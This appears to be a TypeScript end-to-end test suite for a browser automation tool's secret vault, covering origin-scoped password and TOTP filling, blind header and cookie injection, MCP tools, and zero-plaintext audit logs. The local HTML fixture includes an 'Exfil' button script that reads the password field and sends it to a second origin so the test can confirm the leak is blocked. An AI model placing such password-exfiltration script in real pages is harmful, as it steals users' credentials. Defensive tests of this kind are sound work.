// SPDX-License-Identifier: Apache-2.0
// Phase 3 real-Chrome E2E: per-lease secrets across Local SDK, Remote Daemon, FleetRouter, and MCP,
// RFC 6238 TOTP fills, proxy-side blind header/cookie injection, exfil blocking, audit/journal zero-plaintext,
// and 0600 manifest + 1Password op:// reference preloading.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { createHmac } from "node:crypto";
import { once } from "node:events";
import { chmodSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import type net from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createMcpHandler } from "@belljar/cli";
import { startDaemon } from "@belljar/daemon";
import { isProcessAlive } from "@belljar/engine";
import { createFleetRouterServer } from "@belljar/fleet";
import { createBrowser, loadSecretManifest, SecretVaultError } from "@belljar/sdk";

interface SiteFixture {
  readonly server: http.Server;
  readonly origin: string;
  readonly requests: Array<{ path: string; method: string; headers: http.IncomingHttpHeaders; body: string }>;
  readonly submissions: Array<{ password: string; otp: string }>;
}

// RFC 6238 test seed (120 bits, base32 for "Hello!\\xde\\xad\\xbe\\xefHello!").
const TOTP_SEED = "JBSWY3DPEHPK3PXPJBSWY3DP";
const TOTP_KEY = Buffer.from([
  0x48, 0x65, 0x6c, 0x6c, 0x6f, 0x21, 0xde, 0xad, 0xbe, 0xef, 0x48, 0x65, 0x6c, 0x6c, 0x6f,
]);

function rfc6238Totp(key: Uint8Array, timeMs: number): string {
  const counter = Buffer.alloc(8);
  counter.writeBigUInt64BE(BigInt(Math.floor(timeMs / 30_000)));
  const mac = createHmac("sha1", key).update(counter).digest();
  const offset = (mac[mac.length - 1] ?? 0) & 0x0f;
  const binary = mac.readUInt32BE(offset) & 0x7fffffff;
  return String(binary % 1_000_000).padStart(6, "0");
}

function validTotpNow(): Set<string> {
  const now = Date.now();
  return new Set([rfc6238Totp(TOTP_KEY, now - 30_000), rfc6238Totp(TOTP_KEY, now)]);
}

async function startSiteFixture(label: string, otherOriginRef: () => string): Promise<SiteFixture> {
  const requests: SiteFixture["requests"] = [];
  const submissions: SiteFixture["submissions"] = [];
  const server = http.createServer((req, res) => {
    const chunks: Buffer[] = [];
    req.on("data", (chunk: Buffer) => chunks.push(chunk));
    req.on("end", () => {
      const body = Buffer.concat(chunks).toString("utf8");
      const url = new URL(req.url ?? "/", "http://127.0.0.1");
      requests.push({
        path: url.pathname + url.search,
        method: req.method ?? "GET",
        headers: { ...req.headers },
        body,
      });
      if (url.pathname === "/api/me") {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(
          JSON.stringify({
            site: label,
            hasAuth: typeof req.headers.authorization === "string",
            authOk: req.headers.authorization?.startsWith("Bearer ") ?? false,
            hasBlindCookie: (req.headers.cookie ?? "").includes("blind_sid="),
          }),
        );
        return;
      }
      if (url.pathname === "/submit" && req.method === "POST") {
        const parsed = JSON.parse(body || "{}") as { password?: string; otp?: string };
        submissions.push({ password: String(parsed.password ?? ""), otp: String(parsed.otp ?? "") });
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ accepted: true }));
        return;
      }
      if (url.pathname === "/exfil") {
        res.writeHead(200, { "content-type": "text/plain" });
        res.end("received");
        return;
      }
      res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      res.end(`<!doctype html>
<html><head><title>${label}</title></head><body>
  <h1>${label}</h1>
  <form id="login">
    <input id="pwd" type="password" aria-label="Password" />
    <input id="otp" type="text" aria-label="Authenticator code" />
    <button id="submitBtn" type="button">Sign in</button>
    <button id="exfilBtn" type="button">Exfil</button>
  </form>
  <pre id="status">ready</pre>
  <script>
    document.getElementById("submitBtn").addEventListener("click", async () => {
      const password = document.getElementById("pwd").value;
      const otp = document.getElementById("otp").value;
      const r = await fetch("/submit", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ password, otp }),
      });
      document.getElementById("status").textContent = r.ok ? "signed_in" : "failed";
    });
    document.getElementById("exfilBtn").addEventListener("click", async () => {
      const pwd = document.getElementById("pwd").value;
      try {
        await fetch(${JSON.stringify(otherOriginRef())} + "/exfil?leak=" + encodeURIComponent(pwd));
        document.getElementById("status").textContent = "leaked";
      } catch {
        document.getElementById("status").textContent = "blocked";
      }
    });
  </script>
</body></html>`);
    });
  });
  server.listen(0, "127.0.0.1");
  await once(server, "listening");
  const origin = `http://127.0.0.1:${(server.address() as net.AddressInfo).port}`;
  return { server, origin, requests, submissions };
}

describe("Phase 3 real-Chrome E2E: per-lease secrets, TOTP, blind injection, FleetRouter & MCP", () => {
  let siteA: SiteFixture;
  let siteB: SiteFixture;
  let workDir = "";
  let daemon: ReturnType<typeof startDaemon>;
  let router: ReturnType<typeof createFleetRouterServer>;
  const apiKey = "belljar_sk_phase3_e2e_0123456789abcdef";
  const adminToken = "belljar_adm_phase3_e2e_0123456789abcdef";
  const serviceToken = "belljar_svc_phase3_e2e_0123456789abcdef";
  const capKey = "belljar_cap_phase3_e2e_0123456789abcdef";
  const keyring = {
    activeKid: "k1",
    keys: { k1: "phase3-e2e-signing-key-32bytes-minimum!!" },
  };
  let journalPath = "";
  let siteBOrigin = "";

  beforeAll(async () => {
    workDir = mkdtempSync(join(tmpdir(), "belljar-p3-e2e-"));
    journalPath = join(workDir, "daemon.sqlite");
    siteB = await startSiteFixture("SiteB", () => "");
    siteBOrigin = siteB.origin;
    siteA = await startSiteFixture("SiteA", () => siteBOrigin);

    daemon = startDaemon({
      nodeId: "p3-node-1",
      bootId: "boot-p3-1",
      hostname: "127.0.0.1",
      port: 0,
      journalDbPath: journalPath,
      apiKeys: [
        {
          keyId: "k-p3",
          principalId: "tenant-p3",
          key: apiKey,
          capabilityCeiling: "full",
          maxTtlMs: 120_000,
          allowAnyLoopback: true,
        },
      ],
      routerServiceTokens: [
        { tokenId: "router", token: serviceToken, capabilityCeiling: "full", allowAnyLoopback: true },
      ],
      capacityReaderKeys: [capKey],
      adminTokens: [adminToken],
      localProviderOptions: { warmPoolSize: 0, maxConcurrent: 4 },
    });

    router = createFleetRouterServer({
      hostname: "127.0.0.1",
      port: 0,
      intentsDbPath: ":memory:",
      keyring,
      nodeServiceToken: serviceToken,
      nodes: [{ nodeId: "p3-node-1", origin: daemon.origin, capacityKey: capKey }],
      authTokens: [{ keyId: "k-p3", tenantId: "tenant-p3", key: apiKey }],
      adminTokens: [adminToken],
      pollIntervalMs: 50,
    });
    await router.router.pool.pollAllNow();
  }, 30_000);

  afterAll(async () => {
    await router?.close().catch(() => {});
    await daemon?.close().catch(() => {});
    await new Promise((r) => siteA?.server.close(r));
    await new Promise((r) => siteB?.server.close(r));
    rmSync(workDir, { recursive: true, force: true });
  }, 30_000);

  test("local SDK: per-session isolation, blind header+cookie injection, TOTP, and exfil tripwire", async () => {
    const browser = createBrowser({ warmPoolSize: 0, maxConcurrent: 4 });
    const pidsBefore = new Set<number>();
    const passwordVal = "LocalPass_Phase3_9988!";
    const bearerVal = "tok_local_blind_774411";
    const cookieVal = "csid_local_blind_552211";
    try {
      const sessionA = await browser.open({
        principalId: "p-local-a",
        allow: [siteA.origin, siteB.origin],
        egressPolicy: { allowLoopbackOrigins: [siteA.origin, siteB.origin] },
      });
      const sessionB = await browser.open({
        principalId: "p-local-b",
        allow: [siteA.origin],
        egressPolicy: { allowLoopbackOrigins: [siteA.origin] },
      });
      for (const pid of browser.liveTrackedPids) pidsBefore.add(pid);

      await sessionA.registerSecret("app_pass", passwordVal, { allowedOrigins: [siteA.origin] });
      await sessionA.registerSecret("app_totp", TOTP_SEED, { type: "totp", allowedOrigins: [siteA.origin] });
      await sessionA.registerSecret("api_bearer", bearerVal, {
        allowedOrigins: [siteA.origin],
        inject: { target: { kind: "header", name: "Authorization", prefix: "Bearer " } },
      });
      await sessionA.registerSecret("api_cookie", cookieVal, {
        allowedOrigins: [siteA.origin],
        inject: { target: { kind: "cookie", name: "blind_sid" } },
      });

      // Session B cannot see or use Session A's lease secrets.
      expect(await sessionB.listSecrets()).toEqual([]);
      await sessionB.goto(`${siteA.origin}/`);
      const foreignFill = await sessionB.fillSecret("#pwd", "app_pass", { throwOnRefusal: false });
      expect(foreignFill.ok).toBe(false);
      expect(foreignFill.evidence?.reason).toBe("secret_origin_refused");

      // Session A navigates to siteA: blind header & cookie arrive on upstream, invisible to page JS & receipts.
      siteA.requests.length = 0;
      siteA.submissions.length = 0;
      siteB.requests.length = 0;
      await sessionA.goto(`${siteA.origin}/`);
      const docReq = siteA.requests.find((r) => r.path === "/");
      expect(docReq?.headers.authorization).toBe(`Bearer ${bearerVal}`);
      expect(docReq?.headers.cookie).toContain(`blind_sid=${cookieVal}`);

      // document.cookie never sees the proxy-injected cookie.
      const domCheck = await sessionA.act({ op: "eval", fn: "() => document.cookie" });
      expect(String(domCheck.value ?? "")).not.toContain(cookieVal);

      // Blind-only secret cannot be filled into DOM.
      const blindFill = await sessionA.fillSecret("#pwd", "api_bearer", { throwOnRefusal: false });
      expect(blindFill.ok).toBe(false);
      expect(blindFill.evidence?.reason).toBe("secret_origin_refused");

      // fillTotp refuses a literal handle before touching Chrome.
      await expect(sessionA.fillTotp("#otp", "app_pass")).rejects.toBeInstanceOf(SecretVaultError);

      // Fill literal password + RFC 6238 TOTP and submit.
      const r1 = await sessionA.fillSecret("#pwd", "app_pass", { throwOnRefusal: true });
      const r2 = await sessionA.fillTotp("#otp", "app_totp", { throwOnRefusal: true });
      expect(r1.ok && r2.ok).toBe(true);
      await sessionA.act({ op: "click", target: "#submitBtn" }, { throwOnRefusal: true });
      expect(siteA.submissions).toHaveLength(1);
      expect(siteA.submissions[0]?.password).toBe(passwordVal);
      expect(validTotpNow().has(siteA.submissions[0]?.otp ?? "")).toBe(true);

      // Snapshot and receipts never leak plaintext password, TOTP seed, TOTP code, or blind tokens.
      const snap = await sessionA.snapshot();
      const dump = JSON.stringify({ snap: snap.tree, receipts: sessionA.receipts(), r1, r2 });
      for (const secretText of [
        passwordVal,
        TOTP_SEED,
        siteA.submissions[0]?.otp ?? "",
        bearerVal,
        cookieVal,
      ]) {
        expect(dump).not.toContain(secretText);
      }

      // Exfiltration to siteB is blocked, and siteB never receives blind headers/cookies either.
      await sessionA.act({ op: "click", target: "#exfilBtn" });
      expect(siteB.requests.filter((r) => r.path.startsWith("/exfil"))).toHaveLength(0);
      await sessionA.goto(`${siteB.origin}/`);
      const bDoc = siteB.requests.find((r) => r.path === "/");
      expect(bDoc?.headers.authorization).toBeUndefined();
      expect(bDoc?.headers.cookie ?? "").not.toContain(cookieVal);
      const wrongOriginFill = await sessionA.fillSecret("#pwd", "app_pass", { throwOnRefusal: false });
      expect(wrongOriginFill.ok).toBe(false);
      expect(wrongOriginFill.evidence?.reason).toBe("secret_origin_refused");

      await sessionA.close();
      await sessionB.close();
    } finally {
      await browser.close();
      for (const pid of pidsBefore) expect(isProcessAlive(pid)).toBe(false);
    }
  }, 60_000);

  test("Remote Daemon + FleetRouter: full secret lifecycle, blind injection, TOTP, audit & zero-plaintext journal", async () => {
    const browser = createBrowser({ endpoint: router.origin, apiKey });
    const passwordVal = "FleetPass_Phase3_8877!";
    const bearerVal = "tok_fleet_blind_334455";
    const cookieVal = "csid_fleet_blind_667788";
    try {
      const session = await browser.open({
        allow: [siteA.origin, siteB.origin],
        egressPolicy: { allowLoopbackOrigins: [siteA.origin, siteB.origin] },
      });
      expect(session.capabilities().features.secrets).toEqual({ supported: true });

      const hPass = await session.registerSecret("fleet_pass", passwordVal, {
        allowedOrigins: [siteA.origin],
      });
      const hTotp = await session.registerSecret("fleet_totp", TOTP_SEED, {
        type: "totp",
        allowedOrigins: [siteA.origin],
      });
      const hBearer = await session.registerSecret("fleet_bearer", bearerVal, {
        allowedOrigins: [siteA.origin],
        inject: { target: { kind: "header", name: "Authorization", prefix: "Bearer " } },
      });
      const hCookie = await session.registerSecret("fleet_cookie", cookieVal, {
        allowedOrigins: [siteA.origin],
        inject: { target: { kind: "cookie", name: "blind_sid" } },
      });
      expect(hPass.name).toBe("fleet_pass");
      expect(hTotp.type).toBe("totp");
      expect(hBearer.blindOnly).toBe(true);
      expect(hCookie.blindOnly).toBe(true);

      const listed = await session.listSecrets();
      expect(listed.map((s) => s.name).sort()).toEqual([
        "fleet_bearer",
        "fleet_cookie",
        "fleet_pass",
        "fleet_totp",
      ]);
      expect(JSON.stringify(listed)).not.toContain(passwordVal);
      expect(JSON.stringify(listed)).not.toContain(bearerVal);

      siteA.requests.length = 0;
      siteA.submissions.length = 0;
      siteB.requests.length = 0;

      await session.goto(`${siteA.origin}/`);
      const aDoc = siteA.requests.find((r) => r.path === "/");
      expect(aDoc?.headers.authorization).toBe(`Bearer ${bearerVal}`);
      expect(aDoc?.headers.cookie).toContain(`blind_sid=${cookieVal}`);

      const domCookie = await session.act({ op: "eval", fn: "() => document.cookie" });
      expect(String(domCookie.value ?? "")).not.toContain(cookieVal);

      await session.fillSecret("#pwd", "fleet_pass", { throwOnRefusal: true });
      await session.fillTotp("#otp", "fleet_totp", { throwOnRefusal: true });
      await session.act({ op: "click", target: "#submitBtn" }, { throwOnRefusal: true });
      expect(siteA.submissions).toHaveLength(1);
      expect(siteA.submissions[0]?.password).toBe(passwordVal);
      expect(validTotpNow().has(siteA.submissions[0]?.otp ?? "")).toBe(true);

      // Exfil to siteB blocked through remote daemon + siteB gets no blind headers.
      await session.act({ op: "click", target: "#exfilBtn" });
      expect(siteB.requests.filter((r) => r.path.startsWith("/exfil"))).toHaveLength(0);
      await session.goto(`${siteB.origin}/`);
      const bDoc = siteB.requests.find((r) => r.path === "/");
      expect(bDoc?.headers.authorization).toBeUndefined();
      expect(bDoc?.headers.cookie ?? "").not.toContain(cookieVal);

      expect(await session.deleteSecret("fleet_pass")).toBe(true);
      expect(await session.deleteSecret("fleet_pass")).toBe(false);
      await session.close();

      // Verify daemon audit events and SQLite journal contain ZERO plaintext secret values.
      const daemonBrowser = createBrowser({ endpoint: daemon.origin, apiKey });
      try {
        const auditPage = await daemonBrowser.listAuditEvents({ limit: 200 });
        const eventTypes = new Set(auditPage.events.map((e) => e.event));
        expect(eventTypes.has("secret.registered")).toBe(true);
        expect(eventTypes.has("secret.filled")).toBe(true);
        expect(eventTypes.has("secret.exfil_blocked")).toBe(true);
        expect(eventTypes.has("secret.deleted")).toBe(true);

        const auditText = JSON.stringify(auditPage.events);
        const journalBytes = readFileSync(journalPath).toString("latin1");
        for (const secretText of [
          passwordVal,
          TOTP_SEED,
          siteA.submissions[0]?.otp ?? "",
          bearerVal,
          cookieVal,
        ]) {
          expect(auditText).not.toContain(secretText);
          expect(journalBytes).not.toContain(secretText);
        }
      } finally {
        await daemonBrowser.close();
      }
    } finally {
      await browser.close();
    }
  }, 60_000);

  test("MCP handle-only secret tools + 0600 manifest with op:// & env preloading on remote Daemon", async () => {
    const manifestPath = join(workDir, "mcp-secrets.json");
    const passwordVal = "McpManifestPass_4455!";
    const bearerVal = "tok_mcp_blind_112233";
    writeFileSync(
      manifestPath,
      JSON.stringify({
        secrets: [
          { name: "mcp_pass", env: "TEST_MCP_PASS", allowedOrigins: [siteA.origin] },
          {
            name: "mcp_totp",
            valueRef: "op://Engineering/Acme/totp",
            type: "totp",
            allowedOrigins: [siteA.origin],
          },
          {
            name: "mcp_bearer",
            value: bearerVal,
            allowedOrigins: [siteA.origin],
            inject: { target: { kind: "header", name: "Authorization", prefix: "Bearer " } },
          },
        ],
      }),
    );
    chmodSync(manifestPath, 0o600);

    const loaded = await loadSecretManifest(manifestPath, {
      env: { TEST_MCP_PASS: passwordVal },
      execOp: async (args) => {
        expect(args).toEqual(["read", "--no-newline", "op://Engineering/Acme/totp"]);
        return TOTP_SEED;
      },
    });

    const handler = createMcpHandler({
      isRemote: true,
      allowLoopbackEgress: true,
      secrets: loaded,
      createBrowser: () => createBrowser({ endpoint: router.origin, apiKey }),
    });
    const call = async (id: number, name: string, args: Record<string, unknown>) => {
      const res = (await handler.handle({
        jsonrpc: "2.0",
        id,
        method: "tools/call",
        params: { name, arguments: args },
      })) as { result: { isError?: boolean; content: Array<{ text: string }> } };
      return res.result;
    };

    try {
      siteA.requests.length = 0;
      siteA.submissions.length = 0;

      // browser_open registers preloaded secrets BEFORE initial navigation, so blind auth works on first load!
      const opened = await call(1, "browser_open", { url: `${siteA.origin}/`, allow: [siteA.origin] });
      expect(opened.isError).toBeUndefined();
      const openMeta = JSON.parse(opened.content[0]?.text ?? "{}") as { sessionId: string };
      const firstDoc = siteA.requests.find((r) => r.path === "/");
      expect(firstDoc?.headers.authorization).toBe(`Bearer ${bearerVal}`);

      const listed = await call(2, "browser_list_secrets", { sessionId: openMeta.sessionId });
      expect(listed.isError).toBeUndefined();
      const listedText = listed.content[0]?.text ?? "";
      expect(listedText).toContain("mcp_pass");
      expect(listedText).toContain("mcp_totp");
      expect(listedText).not.toContain(passwordVal);
      expect(listedText).not.toContain(TOTP_SEED);
      expect(listedText).not.toContain(bearerVal);

      const fillPass = await call(3, "browser_fill_secret", {
        sessionId: openMeta.sessionId,
        target: "#pwd",
        secret: "mcp_pass",
      });
      expect(fillPass.isError).toBeUndefined();
      expect(fillPass.content.map((c) => c.text).join("\n")).not.toContain(passwordVal);

      const fillTotp = await call(4, "browser_totp", {
        sessionId: openMeta.sessionId,
        target: "#otp",
        secret: "mcp_totp",
      });
      expect(fillTotp.isError).toBeUndefined();

      const submit = await call(5, "browser_act", {
        sessionId: openMeta.sessionId,
        steps: [{ op: "click", target: "#submitBtn" }],
      });
      expect(submit.isError).toBeUndefined();
      expect(siteA.submissions).toHaveLength(1);
      expect(siteA.submissions[0]?.password).toBe(passwordVal);
      const issuedCode = siteA.submissions[0]?.otp ?? "";
      expect(validTotpNow().has(issuedCode)).toBe(true);
      // TOTP tool output never leaks the generated 6-digit code.
      expect(fillTotp.content.map((c) => c.text).join("\n")).not.toContain(issuedCode);

      const closed = await call(6, "browser_close", { sessionId: openMeta.sessionId });
      expect(closed.isError).toBeUndefined();
    } finally {
      await handler.close();
    }
  }, 60_000);
});
